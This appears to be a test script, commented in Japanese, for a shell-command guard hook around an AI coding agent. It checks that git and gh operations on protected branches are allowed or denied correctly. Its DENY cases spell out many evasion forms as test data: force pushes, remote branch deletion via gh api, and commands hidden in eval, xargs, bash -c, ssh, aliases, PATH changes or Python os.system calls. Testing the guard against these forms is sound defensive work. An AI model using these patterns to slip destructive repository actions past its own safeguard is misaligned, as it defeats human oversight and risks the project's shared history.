t ALLOW "python3 scripts/ci/basic_checks.py"
t ALLOW "src/pdm/cli/test.py"           "$WORK/on_feature" Edit
t ALLOW "git switch -c feature/3-z"

echo "== 出力の向け先と heredoc の本文（#400。 bash が引数・命令として読まない物は外して読む） =="
# 作業 Branch への向け先つきの push と、 向け先つきの一覧（Issue の 1）
t DENY  "git push -q origin feature/1-x 2>&1 | tail -2"   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  "git -C $WORK/on_feature push -q origin feature/1-x 2>&1 | tail -2" "$WORK/on_main"   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW "git push origin feature/1-x 2>/dev/null"
t ALLOW "git push origin feature/1-x >push.log 2>&1"
t ALLOW "git push origin feature/1-x > /dev/null 2>&1"
t ALLOW "git push origin feature/1-x &>push.log"
t ALLOW "git push 2>&1 origin feature/1-x"
t DENY  "git push -u origin HEAD 2>&1 | tail -2"   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  "cd $WORK/on_feature && git push origin feature/1-x 2>&1 | tail -2 && echo done" "$WORK/on_main"   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  "bash -c 'git push origin feature/1-x 2>&1'"   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW "git tag 2>&1"
t ALLOW "git branch -D feature/old >/dev/null 2>&1"
# 向け先を付けても、 作業 Branch でない Branch への push・削除・付け替え・タグ・force は止める
t DENY  "git push origin main 2>&1 | tail -2"
t DENY  "git -C $WORK/on_feature push origin main 2>&1 | tail -2"
t DENY  "git -C $WORK/on_main push 2>&1 | tail -2"
t DENY  "git push 2>&1 | tail -2"                          "$WORK/on_main"
t DENY  "git push origin legacy_line >/dev/null 2>&1"
t DENY  "git push 2>&1 origin main"
t DENY  "2>&1 git push origin main"
t DENY  "git 2>&1 push origin main"
t DENY  "git push origin feature/1-x main 2>&1"
t DENY  "git push origin feature/1-x >/dev/null 2>&1 && git push origin main 2>&1"
t DENY  "git push --force origin feature/1-x 2>&1"
t DENY  "git push origin :main 2>&1"
t DENY  "git push -d origin main 2>/dev/null"
t DENY  "git push origin --tags 2>&1"
t DENY  "git push origin v0.9.0 2>&1 | tail -2"
t DENY  "git tag v1.2.3 >/dev/null 2>&1"
t DENY  "git branch -D legacy_line 2>&1"
t DENY  "git commit -m x 2>&1 | tail -1"                   "$WORK/on_main"
t DENY  "gh api -X POST repos/o/r/issues 2>&1"
t DENY  "git push origin main>log"
t DENY  "git push origin 2024&>/dev/null"
t DENY  "git push origin '>legacy' 2>&1"
# 先が引用・逃がし・記号を含む向け先も、 bash と同じく書き先と読む（push の先ではない）
t ALLOW "git push origin feature/1-x >'main' 2>&1"   # 段 4 の作り直し（#597）で ALLOW: ② 引用した向け先の先は書き先（前は refspec と読んで止めた）
t ALLOW "git push origin feature/1-x >x:main"        # 段 4 の作り直し（#597）で ALLOW: ② 向け先の先の x:main は書き先（前は refspec と読んで止めた）
t DENY  "echo \\>|git push origin main"
t DENY  "echo '>'&git push origin main"
t DENY  "echo \\>&git push origin main"
t DENY  "echo x\\<&git push origin main"
# 前の読み方が中身を読めない命令（行の継ぎ・置き換え・変数・{a,b}・eval・xargs・引用の中の区切り）が
# あるときは、 向け先を外さない（向け先の語がたまたま止めていた形を通さない）
t DENY  $'git push >/dev/null 2>&1 \\\norigin main'
t DENY  "git push >/dev/null 2>&1 -o 'a;b' origin main"
t DENY  "x='git push origin main'; git push origin feature/1-x 2>&1; eval \$x"
t DENY  "echo main | xargs git push origin 2>&1"
t DENY  "git push origin {feature/1-x,main} 2>&1"
t DENY  "ssh h 'cd r; git push origin' 2>&1"
t DENY  $'git push origin feature/1-x 2>&1\necho `git push origin main`'
# 何も外さない形（前の読み方）でも、 向け先の & で命令を割らず、 命令の名前の前の向け先も剥がして調べる
t DENY  'git push 2>&1 origin main "$x"'
t DENY  'git push &>/dev/null origin main "$x"'
t DENY  'git push 2>&1 -o "a;b" origin main'
t DENY  'git push -o "a;b" origin main'
t DENY  "git push -o 'a|b' origin main 2>&1 | tail -2"
t ALLOW 'git push -o "a;b" origin feature/1-x'
t DENY  'git commit -m "a; b" 2>&1 | tail -1'   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  'git commit -m "a; b" 2>&1 | tail -1'                 "$WORK/on_main"
# 長い文（128KB に近い）でも、 判定は文の長さに比例する時間で終わる（つなぐ所が 2 乗で増えない）
# 時間は、 判定にかかった CPU 時間（子の process の user + sys）で測る。 壁の時計では、 機械が混むと（ほかの検査と
# 同時に流れるなど）延びて、 2 乗で増えていなくても上限を超える（#420。 混んだ機械で 2 秒余りの判定が 24 秒になった）。
# `times` は fork せずに流す（command 置換や管の中では、 子の時間が数えられない）
tt() {
  _mine || return 0
  local exp="$1" cmd="$2" limit="$3" used got
  times > "$WORK/cpu0"
  got="$(run_hook "$cmd" "$WORK/on_feature")"
  times > "$WORK/cpu1"
  used="$(awk 'FNR == 2 { split($1, u, /[ms]/); split($2, s, /[ms]/); v[FILENAME] = u[1]*60 + u[2] + s[1]*60 + s[2] }
               END { printf "%.1f", v[ARGV[2]] - v[ARGV[1]] }' "$WORK/cpu0" "$WORK/cpu1")"
  if [ "$got" = "$exp" ] && awk -v u="$used" -v l="$limit" 'BEGIN { exit !(u <= l) }'; then PASS=$((PASS+1));
  else FAIL=$((FAIL+1)); _ng '  NG  長い文（%s 字）: 期待=%s 実際=%s・CPU %s 秒（上限 %s 秒）\n' "${#cmd}" "$exp" "$got" "$used" "$limit"; fi
}
tt DENY  "git commit -m '$(printf ';x%.0s' $(seq 1 63000))' && git push origin main" 10
tt ALLOW "git commit -m '$(printf 'a;%.0s' $(seq 1 12000))'" 10
t DENY  "git push 2>&'1' origin main"
t DENY  '>/dev/null git push origin main "$x"'
t DENY  '2>&1 env git push origin main "$x"'
t DENY  '2> /dev/null git commit -m "$x"'                     "$WORK/on_main"
t DENY  $'x=1 python3 - <<\'EOF\'\nprint(1)\nEOF\ngit push 2>&1 origin main'
t ALLOW 'git status 2>&1 | head -3; echo "$x"'
t ALLOW '>/dev/null git push origin feature/1-x'
t ALLOW 'cd "$R" && git push origin feature/1-x &>/dev/null'
t DENY  'x=$(git rev-parse HEAD); git push origin feature/1-x &>/dev/null'   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW 'git push -u origin feature/1-x &> out.log; echo $?'
t ALLOW 'git branch -D feature/old &>/dev/null; echo $?'
t DENY  'x=$(git rev-parse HEAD); git push origin main &>/dev/null'
t DENY  'git push -u origin main &> out.log; echo $?'
t DENY  'git branch -D legacy_line &>>/dev/null; echo $?'
t DENY  'git push &>/dev/null; echo $?'                       "$WORK/on_main"
t DENY  "git push origin feature/1-x '&>main'; echo \$?"
t DENY  "git push origin 'feature/1-x &>main '; echo \$?"
t DENY  "git push origin 'feature/1-x main'"
t DENY  "git push origin 'feature/1-x..main'"
# cd は前と同じくすべて追い、 git は、 前の読み方が使う場所と、 確かでない cd（引用の外で逃がしていない
# 管・& の中・Python の本文の行・命令の名前の前の向け先の後ろ）を追わなかったときの場所でも調べる
t DENY  ">/dev/null cd $WORK/on_feature | true; git commit -m x"   "$WORK/on_main"
t DENY  "cd $WORK/on_feature | true; git commit -m x"              "$WORK/on_main"
t DENY  "true | cd $WORK/on_feature; git commit -m x"              "$WORK/on_main"
t DENY  "cd $WORK/on_feature & git commit -m x"                    "$WORK/on_main"
t DENY  "cd $WORK/on_feature && git commit -m x 2>&1 | tail -1"    "$WORK/on_main"   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  "cd $WORK/on_feature || exit 1; git commit -m x"           "$WORK/on_main"   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  "(>/dev/null cd $WORK/on_feature); git commit -m x"       "$WORK/on_main"
t DENY  "python3 - <<'EOF'"$'\ncd '"$WORK/on_feature"$' | true\nimport os\nos.system("git commit -am x")\nEOF'   "$WORK/on_main"
t DENY  "true | cd $WORK/on_main; git commit -m x"                  "$WORK/on_feature"
t DENY  "cd $WORK/on_main | true; git commit -m x"                  "$WORK/on_feature"
t DENY  "cd $WORK/on_main & git push"                               "$WORK/on_feature"
t DENY  "true | cd $WORK/on_main; cd $WORK/on_feature | true; git commit -m x"   "$WORK/on_feature"
t DENY  "cd $WORK/on_main | true; cd $WORK/on_feature; git commit -m x"         "$WORK/on_main"   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW ">/dev/null cd $WORK/on_feature; git commit -m x"           "$WORK/on_main"   # 段 4 の作り直し（#597）で ALLOW: ② bash は命令の名前の前の向け先の後ろの cd も今の shell で流す（作業 Branch の上の commit）
t DENY  ">/dev/null cd $WORK/on_main && git commit -m \"\$m\""      "$WORK/on_feature"
t ALLOW "cd 2>/dev/null $WORK/on_feature; git push"                 "$WORK/on_main"   # 段 4 の作り直し（#597）で ALLOW: ② 引数の前の向け先は cd の先ではない（作業 Branch へ移る。 前は 2>/dev/null を先と読んだ）
t ALLOW "true 2>&cd $WORK/on_main; git commit -m x"                 "$WORK/on_feature"   # 段 4 の作り直し（#597）で ALLOW: ② 2>&cd は bash では向け先の誤り（ambiguous redirect）で、 cd は流れない
t ALLOW "true >/dev/null >/dev/null 2>&cd $WORK/on_main; git commit -m x"   "$WORK/on_feature"   # 段 4 の作り直し（#597）で ALLOW: ② 上と同じ
t DENY  "python3 - <<'EOF'"$'\ncd = 1\nimport os\nos.system("git commit -am x")\nEOF'   "$WORK/on_main"
t ALLOW "cd \"$WORK/f&x\" && git commit -m x"                       "$WORK/on_main"
t ALLOW "cd $WORK/f\\&x && git commit -m x"                         "$WORK/on_main"
t DENY  "cd \"$WORK/m|y\" && git push"                              "$WORK/on_feature"
t DENY  "cd '$WORK/m|y' && git push -u origin HEAD"                 "$WORK/on_feature"
t DENY  "cd $WORK/m\\|y && git push"                                "$WORK/on_feature"
# cd の先のほかの読み方（引数の前の向け先を剥がした先・引用の中の区切りで割れた道をつないだ先）でも調べる
t DENY  "cd \"$WORK/m|y\" && git commit -m x"
t DENY  "cd $WORK/m\\|y && git commit -m x"
t DENY  "echo 'a|b' & cd &>/dev/null $WORK/on_main && git commit -m x"
t DENY  "cd 2>/dev/null $WORK/on_main && git commit -m \"\$m\""
t ALLOW "cd \"$WORK/m|y\" && cd $WORK/on_feature && git commit -m x"
# 長い向け先の後ろの 2>&cd も、 bash と同じく向け先の誤りと読む（cd は流れない）
_LONG="$(printf 'a%.0s' $(seq 1 200))"
t ALLOW "true 2>$_LONG 2>&cd $WORK/on_main; git commit -m x"   # 段 4 の作り直し（#597）で ALLOW: ② 上の 2>&cd と同じ
# Python の文字列の中の cd と、 本文の後ろの行の cd は、 その前・外の git の場所を変えない
t DENY  "python3 - <<'EOF'"$'\nimport os\nos.system("cd '"$WORK/on_main"$' && git status")\nEOF\ngit commit -m x'   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW "python3 - <<'EOF'"$'\nimport os\nos.system("git commit -am x")\ncd '"$WORK/on_main"$'\nEOF'
t ALLOW "python3 - <<'EOF'"$'\ngit commit -am x\ncd '"$WORK/on_main"$'\nEOF'
# 注釈・heredoc の本文の中の字は、 命令の頭にならない（その中の cd・引用は、 確かな cd の読み方を変えない）
t DENY  "# it's"$'\n'"cd $WORK/on_main; cd $WORK/on_feature | true"$'\n'"git push -u origin HEAD 2>&1"
t DENY  "# it's"$'\n'"cd $WORK/on_main; cd $WORK/on_feature | true"$'\n'"git commit -m x"
t DENY  "cd $WORK/on_main"$'\n'"cat <<'E'"$'\n'"cd $WORK/on_feature"$'\nE\n'"git push -u origin HEAD 2>&1 | tail -1"
t DENY  "cd $WORK/on_main"$'\n'"bash <<'E'"$'\n'"cd $WORK/on_feature"$'\nE\n'"git push -u origin HEAD 2>&1"
t DENY  "# it's"$'\n'"cd $WORK/on_feature && git commit -m x"   "$WORK/on_main"   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  "cd $WORK/on_feature && cat <<'E'"$'\n'"it's"$'\nE\n'"git commit -m x"   "$WORK/on_main"   # 読めない形の中の書き込み（#472 の 2-A）
# 読めない形（逆引用符など）より後ろの区切りは読まない（その前の cd も、 後ろの区切りが分からなければ確かでない）
t DENY  "cd $WORK/on_feature \`true\` | true; git commit -m x"   "$WORK/on_main"
# 前の読み方の場所は、 包み（bash -c など）の間でも運ぶ。 cd の先の、 離れて書いた向け先も剥がす
t DENY  "git commit -m x; bash -c 'true 2>&cd $WORK/on_main'"
t DENY  "cd 2> /dev/null $WORK/on_main && git commit -m \"\$m\""
# 足す組（cd の先と git）の数の上限（CD_MAX）。 超えたら、 判断できない形として止める
_LOGS="$(for i in $(seq 1 64); do printf 'git log -1 a%s; ' "$i"; done)"
t ALLOW "cd $WORK/on_feature | true; ${_LOGS}true"
t DENY  "cd $WORK/on_feature | true; ${_LOGS}git log -1 a65"
# heredoc の印（`<<'EOF'`）も引数として読まない
t DENY  $'git push origin feature/1-x 2>&1 <<\'EOF\'\nEOF'   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  $'git push origin main <<\'EOF\' 2>&1\nEOF'
# 10 桁以上の数字の後の > は向け先と読まない（int に収まらないと、 bash は fd と読まず、 数字を引数として渡す）
t DENY  "git push origin 99999999999>/dev/null"
t DENY  "git push origin feature/1-x 99999999999>/dev/null"
t DENY  "git push origin --delete 99999999999>/dev/null"
t DENY  "git push origin 2147483647>/dev/null"
t DENY  "git tag 2147483648>/dev/null"
t DENY  "git branch -f 2147483648>/dev/null"
# python3 がコードとして読む heredoc の本文は、 命令として読まない（Issue の 2）
_PYB=$'import subprocess\ndef git(*a):\n    return subprocess.run(["git", *a])\ngit("-c", "x=y", "status")\n'
t ALLOW "python3 - <<'EOF'"$'\n'"${_PYB}EOF"
t ALLOW "python3 - <<EOF"$'\n'"${_PYB}EOF"
t ALLOW "python3 <<'PY'"$'\n'"${_PYB}PY"
t ALLOW "cd $WORK/on_feature && python3 - <<'EOF' 2>&1 | tail -5"$'\n'"${_PYB}EOF"
t DENY  "python3 - <<'EOF'"$'\n'"${_PYB}EOF"$'\n'"git push -q origin feature/1-x 2>&1 | tail -2"   # 読めない形の中の書き込み（#472 の 2-A）
# 本文が shell として流れる形・本文を data として読む形・展開される本文は、 前と同じく本文の行を調べる
t DENY  $'bash <<\'EOF\'\nenv git push origin main\nEOF'
t DENY  $'sh -s <<EOF\nenv git push origin main\nEOF'
t DENY  $'cat <<\'EOF\' | bash\nenv git push origin main\nEOF'
t DENY  $'python3 - <<\'EOF\' | bash\nenv git push origin main\nEOF'
t DENY  $'python3 - <<\'EOF\' | bash\nprint("""\nenv git push origin main\n""")\nEOF'
t DENY  $'python3 - <<\'EOF\' |\nenv git push origin main\nEOF\nbash'
t DENY  $'python3 -c \'import os; os.system(input())\' <<\'EOF\'\nenv git push origin main\nEOF'
t DENY  $'{ python3 - <<\'EOF\'\nenv git push origin main\nEOF\n} | bash'
t DENY  $'if true; then python3 - <<\'EOF\'\nenv git push origin main\nEOF\nfi | bash'
t DENY  $'python3 - <<EOF\nx = "$y"\nenv git push origin main\nEOF'
t DENY  $'bash <<\'EOF\' 2>&1\nenv git push origin main\nEOF'
# 外さない形では、 本文の行を前の読み方で読むので、 印の行（Python の関数の呼び出しの形。 Issue の 2）も
# 前と同じく止まる。 外す形と読み違えたときだけ、 この行は通る
t DENY  $'python3 - <<\'EOF\' | bash\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'python3 - <<\'EOF\' 2>&1 | sh\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'python3 - <<\'EOF\' |\ngit("-c", "x=y", "status")\nEOF\nbash'
t ALLOW $'python3 - <<\'EOF\' |\ngit("-c", "x=y", "status")\nEOF\ntail -2'
t DENY  $'python3 -c \'import sys; exec(sys.stdin.read())\' <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'python3 -i <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'{ python3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF\n} | bash'
t DENY  $'python3 - <<EOF\nx = "$y"\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'cat <<\'EOF\' | python3 -\ngit("-c", "x=y", "status")\nEOF'
# 外さない本文（shell に流れうる）が、 前の読み方で読めない形（逆引用符・置き換え・展開・括弧など）を
# 含むときも、 何も外さない（向け先の語がたまたま止めていた形を通さない）
t DENY  $'git push origin feature/1-x 2>&1; sh <<\'EOF\'\n`git push origin main`\nEOF'
t DENY  $'git push origin feature/1-x 2>&1; bash <<\'EOF\'\necho $(git push origin main)\nEOF'
t DENY  $'sh 2>&1 <<-\'PY\' || git -C . push origin feature/1-x <<E\n`git push origin main`\nPY\nE'
t DENY  $'cat > notes.txt <<\'EOF\'\nplain words\nEOF\ngit push -q origin feature/1-x 2>&1 | tail -2'   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  $'python3 -c - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
# 引用しない本文の展開（$(…) は本文を渡す前に流れる）があるときも、 何も外さない
t DENY  $'git push origin feature/1-x 2>&1 <<EOF\n$(git push origin main)\nEOF'
# python3 などの名前が指す物を替えうる命令と代入（alias・hash・BASH_CMDS・BASH_ALIASES・PATH・source・.）が
# あるときも、 何も外さない
t DENY  $'alias python3=bash\npython3 - <<\'EOF\'\nenv git push origin main\nEOF'
t DENY  $'BASH_CMDS[python3]=/bin/bash; python3 - <<\'EOF\'\nenv git push origin main\nEOF'
t DENY  $'alias python3=bash\npython3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'hash -p /bin/bash python3; python3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'BASH_CMDS[python3]=/bin/bash; python3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'BASH_ALIASES[python3]=bash\npython3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'PATH=/nonexistent/bin:/usr/bin; python3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'export PATH=/nonexistent/bin:/usr/bin\npython3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'source ./env.sh; python3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'. ./env.sh && python3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  "git -C . push origin feature/1-x 2>&1 | tail -2"   # 読めない形の中の書き込み（#472 の 2-A）
# 本文の後ろの命令は調べる。 注釈・引用の中の << と、 終わりの印でない行で、 本文の終わりを読み違えない
t DENY  $'python3 - <<\'EOF\'\nprint(1)\nEOF\ngit push origin main'
t DENY  $'python3 - <<-\'EOF\'\nprint(1)\n\tEOF\ngit push origin main'
t DENY  $'python3 x.py # <<\'EOF\'\ngit push origin main\nEOF'
t DENY  $'python3 -c \'x <<EOF\'\ngit push origin main\nEOF'
t DENY  $'cat <<\'A\'\n A \npython3 - <<\'B\'\nA\ngit push origin main\nB'
t DENY  $'x=$(python3 - <<\'EOF\'\nprint(1)\nEOF_X)\n)\ngit push origin main'
# （印の行で捉える: 本文の中なら通し、 本文の外なら止まる）
t DENY  $'python3 - <<\'EOF\'\nprint(1)\nEOF\ngit("-c", "x=y", "status")'
t DENY  $'python3 - <<-\'EOF\'\nprint(1)\n\tEOF\ngit("-c", "x=y", "status")'
t ALLOW $'python3 - <<\'EOF\'\nprint(1)\n EOF\ngit("-c", "x=y", "status")\nEOF'
t ALLOW $'python3 - <<\'EOF\'\nprint(1)\n\tEOF\ngit("-c", "x=y", "status")\nEOF'
t ALLOW $'python3 - <<\'EOF\'\nprint(1)\nEOF \ngit("-c", "x=y", "status")\nEOF'
t DENY  $'python3 - <<\'EOF\'\n EOF\npython3 - <<\'X\'\nEOF\ngit("-c", "x=y", "status")\nX'
t DENY  $'python3 - # <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF'
t DENY  $'python3 - # <<\'EOF\'\nenv git push origin main\nEOF'
t ALLOW $'python3 - <<\'EOF\' # it\'s\ngit("-c", "x=y", "status")\nEOF'
# 終わりの印が無い本文は、 文の終わりまで（bash と同じ）
t DENY  $'python3 - <<\'EOF\'\nprint(1)\ngit("-c", "x=y", "status")'   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW $'python3 - <<\'EOF\'\ngit("-c", "x=y", "status")\nEOF\nif true; then echo x; fi'   # 段 4 の作り直し（#597）で ALLOW: ③ python3 が読む本文はコード（git(…) は Python の関数の呼び出し）。 後ろの if は書き込みを持たない
t DENY  $'python3 - <<E"O"F\nprint(1)\nEOF\ngit("-c", "x=y", "status")'
t DENY  $'python3 - <<EOF\nprint(1) \\\nEOF\npython3 - <<\'Y\'\nEOF\ngit("-c", "x=y", "status")\nY'
t DENY  $'python3 - <<EOF\nprint(1) \\\nEOF\nenv git push origin main\nEOF'
# 外す本文でも、 shell の区切りの後の git・gh は調べる（Python の文字列の shell の命令を os.system で流す形）
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("""\ngit push origin main\n""")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("cd x && git push origin main")\nEOF'
# shell の命令を流す関数（system・subprocess など）を書いた本文では、 引用の頭から始まる git・gh も調べる
t DENY  $'python3 - <<\'EOF\'\nimport os; os.system(\'git push origin main\')\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport subprocess\nsubprocess.run("git push origin \'main\'", shell=True)\nEOF'
t ALLOW $'python3 - <<\'EOF\' 2>&1\nimport subprocess\nsubprocess.run("git push origin feature/1-x", shell=True)\nEOF'
t ALLOW $'python3 - <<\'EOF\'\nprint("git push origin main は止める")\nEOF'
# 本文の shell の文字列の、 飾り付きの git・gh と、 cd の後の git も、 前と同じく調べる
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("cd . && env git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("cd . && GIT_TRACE=0 git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("true; /usr/bin/git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("true; command git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("true; (git push origin main)")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("true && \\\\git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("x; sudo git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("x; nohup git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("x; { git push origin main; }")\nEOF'
t DENY  $'python3 - <<\'EOF\' > s.sh\nprint("""cd .\nenv git push origin main\n""")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport subprocess\nsubprocess.run("cd x && env gh api -X DELETE repos/o/r/git/refs/heads/feature-1", shell=True)\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport subprocess\nsubprocess.run("true; command gh release create v1", shell=True)\nEOF'
t DENY  "python3 - <<'EOF'"$'\nimport subprocess\nsubprocess.run(\'\'\'\ncd '"$WORK/on_main"$'\ngit commit -am x\n\'\'\', shell=True)\nEOF'
t DENY  "python3 - <<'EOF'"$'\nimport subprocess\nsubprocess.run(\'\'\'\ncd '"$WORK/on_main"$'\ngit push\n\'\'\', shell=True)\nEOF'
t DENY  "python3 - <<'EOF'"$'\nimport os\nos.system(\'true; cd '"$WORK/on_main"$' && git commit -am x\')\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("cd x; env git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("cd x && (git push origin main)")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport subprocess\nsubprocess.run("cd x && GIT_TERMINAL_PROMPT=0 git push origin main", shell=True)\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("cd x && command git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("cd x && /usr/bin/git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("""\nenv git push origin main\n""")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("set -e; git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system(\'env git push origin main\')\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("true && nohup git push origin main")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("{ git push origin main; }")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("cd x && git push --force origin feature/1-x")\nEOF'
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("sudo -u me git push origin main")\nEOF'
# 頭の前の飾り（代入の値など）の中の `git(`・`cd(` の字で、 本物の頭の区切りを除かない
t DENY  $'python3 - <<\'X\'\nimport os\nos.system(\'\'\'\nA=\'git(\' git push origin main\n\'\'\')\nX'
t DENY  $'python3 - <<\'X\'\nimport os\nos.system(\'\'\'\nenv A=\'git(\' git push origin main\n\'\'\')\nX'
t DENY  "python3 - <<'X'"$'\nimport os\nos.system(\'\'\'\nA=\'cd(\' cd '"$WORK/on_main"$'\ngit commit -am x\n\'\'\')\nX'
t DENY  $'python3 - <<\'X\' > s.sh\nprint(\'\'\'\nA=\'git(\' git push origin main\n\'\'\')\nX\nbash s.sh'
# 文字列の中の git と本文の区切り（cd など）は、 元の順で調べる（後ろの cd を前の git に効かせない）
t DENY  $'python3 - <<\'EOF\'\nimport os\nos.system("git commit -am x")\ncd = 1\nEOF'   "$WORK/on_main"
# 文字列の中の cd は、 その文字列の中だけで効く（後ろの命令の対象の Repository を変えない）
t DENY  "cd $WORK/on_main && python3 - <<'EOF'"$'\nimport os\nos.system("cd '"$WORK/on_feature"$' && git status")\nEOF\ngit commit -m x'

echo "== 改行を含む引用の後ろの向け先・cat などが data として読む heredoc の本文・gh api の mutation の語（#420） =="
# 改行を含む commit の文（印の行つき）の後ろの命令の向け先は、 引数として読まない（Issue の 1）
_MSG=$'ガードの直し（#1）\n\n- 1 行目\n\nCo-Authored-By: Example <noreply@example.invalid>\nClaude-Session: https://example.invalid/s'
t DENY  "git commit -qam \"$_MSG\" && git push -q origin feature/1-x 2>&1 | tail -2"   # 読めない形の中の書き込み（#472 の 2-A）
t DENY  "git -C $WORK/on_feature commit -qam \"$_MSG\" && git -C $WORK/on_feature push -u origin feature/1-x 2>&1 | tail -2"   "$WORK/on_main"   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW "git commit -qam \"$_MSG\"; git push origin feature/1-x >/dev/null 2>&1"
t DENY  "git commit -qam '$_MSG' && git push -u origin HEAD 2>&1 | tail -2"   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW "echo \"a"$'\n'"b\" && git push origin feature/1-x 2>&1"
# 同じ形でも、 作業 Branch でない Branch への push・force・削除と、 保護 Branch の上の commit は止める
t DENY  "git commit -qam \"$_MSG\" && git push -q origin main 2>&1 | tail -2"
t DENY  "git commit -qam \"$_MSG\" && git push -q origin HEAD:main 2>&1 | tail -2"
t DENY  "git commit -qam \"$_MSG\" && git push -q --force origin feature/1-x 2>&1 | tail -2"
t DENY  "git commit -qam \"$_MSG\" && git push -q origin +feature/1-x 2>&1 | tail -2"
t DENY  "git commit -qam \"$_MSG\" && git push -q --delete origin main 2>&1 | tail -2"
t DENY  "git commit -qam \"$_MSG\" && git push -q origin :main 2>&1 | tail -2"
t DENY  "git commit -qam \"$_MSG\" && git push -q origin legacy_line >/dev/null 2>&1"
t DENY  "git commit -qam \"$_MSG\" && git push -q origin feature/1-x 2>&1 | tail -2"   "$WORK/on_main"
t DENY  "git -C $WORK/on_main commit -qam \"$_MSG\" && git push -q origin feature/1-x 2>&1 | tail -2"
t DENY  "git commit -qam \"$_MSG\" && git push -u origin HEAD 2>&1 | tail -2"           "$WORK/on_main"
# 引用の中の改行は区切りではない（後ろの作業 Branch への push の 2>&1 を、 push の先と読み違えない）
t ALLOW "gh pr comment 1 --body \"a"$'\n'"b\" && git push origin feature/1-x 2>&1"   # 段 4 の作り直し（#597）で ALLOW: ② 引用の中の改行で割らない
t ALLOW "git -c x.y=1 commit -m \"a"$'\n'"b\" && git push origin feature/1-x 2>&1"   # 段 4 の作り直し（#597）で ALLOW: ② 同じ
t ALLOW "env git commit -m \"a"$'\n'"b\" && git push origin feature/1-x 2>&1"   # 段 4 の作り直し（#597）で ALLOW: ② 同じ
t ALLOW "git tag -l \"a"$'\n'"b\" && git push origin feature/1-x 2>&1"   # 段 4 の作り直し（#597）で ALLOW: ② 同じ
# 行が別なら、 前と同じく外す
t DENY  "gh pr comment 1 --body \"a"$'\n'"b\""$'\n'"git push origin feature/1-x 2>&1"   # 読めない形の中の書き込み（#472 の 2-A）
# cat などが data として読む本文（文書の中の命令の例）は、 命令として読まない（Issue の 2）
_DOC=$'## 手順\n\n```bash\ngit switch -c <作業 Branch>\ngit push -u origin <作業 Branch> 2>&1 | tail -2\n```\n\n- `git push origin main` は止まる\n'
t ALLOW "cat > notes.md <<'EOF'"$'\n'"${_DOC}EOF"
t ALLOW "cat > notes.md <<\"EOF\""$'\n'"${_DOC}EOF"
t ALLOW "cat > notes.md <<\\EOF"$'\n'"${_DOC}EOF"
t ALLOW "cat <<'EOF' > notes.md"$'\n'"${_DOC}EOF"
t ALLOW "cat >> notes.md <<-'EOF'"$'\n'"${_DOC}"$'\t'"EOF"
t ALLOW "cd $WORK/on_feature && mkdir -p d && cat > d/notes.md <<'EOF'"$'\n'"${_DOC}EOF"
t ALLOW "cat <<'EOF' | tee notes.md | head -3"$'\n'"${_DOC}EOF"
